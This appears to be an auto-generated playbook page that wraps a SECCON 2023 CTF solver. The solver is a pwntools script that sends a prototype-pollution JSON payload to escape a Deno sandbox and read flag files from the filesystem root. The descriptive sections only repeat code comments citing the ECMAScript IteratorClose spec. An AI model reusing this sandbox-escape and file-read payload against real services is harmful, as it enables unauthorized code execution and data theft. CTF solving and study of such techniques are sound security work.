# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF6448D20390358E`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202309_SECCON_CTF_2023_Quals/sandbox/deno-ppjail/solver/exploit.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202309_SECCON_CTF_2023_Quals/sandbox/deno-ppjail/solver/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

# ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose # # > 3. Let innerResult be Completion(GetMethod(iterator, "return")). # > 4. If innerResult.[[Type]] is normal, then # >     a. Let return be innerResult.[[Value]]. # >     b. If return is undefined, return ? completion. # >     c. Set innerResult to Completion(Call(return, iterator)).

## Concept

# ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose # # > 3. Let innerResult be Completion(GetMethod(iterator, "return")). # > 4. If innerResult.[[Type]] is normal, then # >     a. Let return be innerResult.[[Value]]. # >     b. If return is undefined, return ? completion. # >     c. Set innerResult to Completion(Call(return, iterator)).

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

# ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose # # > 3. Let innerResult be Completion(GetMethod(iterator, "return")). # > 4. If innerResult.[[Type]] is normal, then # >     a. Let return be innerResult.[[Value]]. # >     b. If return is undefined, return ? completion. # >     c. Set innerResult to Completion(Call(return, iterator)).

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import os
import pwn
import json

io = pwn.remote(os.getenv("SECCON_HOST"), os.getenv("SECCON_PORT"))

payload = """
for (const entry of Deno.readDirSync("/")) {
    if (entry.name.startsWith("flag-")) {
        const flag = new TextDecoder().decode(Deno.readFileSync("/" + entry.name));
        console.log(flag);
    }
}
""".strip()

input_str = json.dumps({
    "constructor": {
        "prototype": {
            # ref. https://tc39.es/ecma262/2023/multipage/abstract-operations.html#sec-iteratorclose
            #
            # > 3. Let innerResult be Completion(GetMethod(iterator, "return")).
            # > 4. If innerResult.[[Type]] is normal, then
            # >     a. Let return be innerResult.[[Value]].
            # >     b. If return is undefined, return ? completion.
            # >     c. Set innerResult to Completion(Call(return, iterator)).
            "return": {
                "__custom__": True,
                "type": "Function",
                "args": [
                    payload,
                ],
            },
        },
    },
    # Cause an error
    "toString": {
        "caller": {},
    },
})

io.sendlineafter(b"Input your JSON: ", input_str.encode())
print(io.recvall().decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202309_SECCON_CTF_2023_Quals/sandbox/deno-ppjail/solver/exploit.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202309_SECCON_CTF_2023_Quals/sandbox/deno-ppjail/solver/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
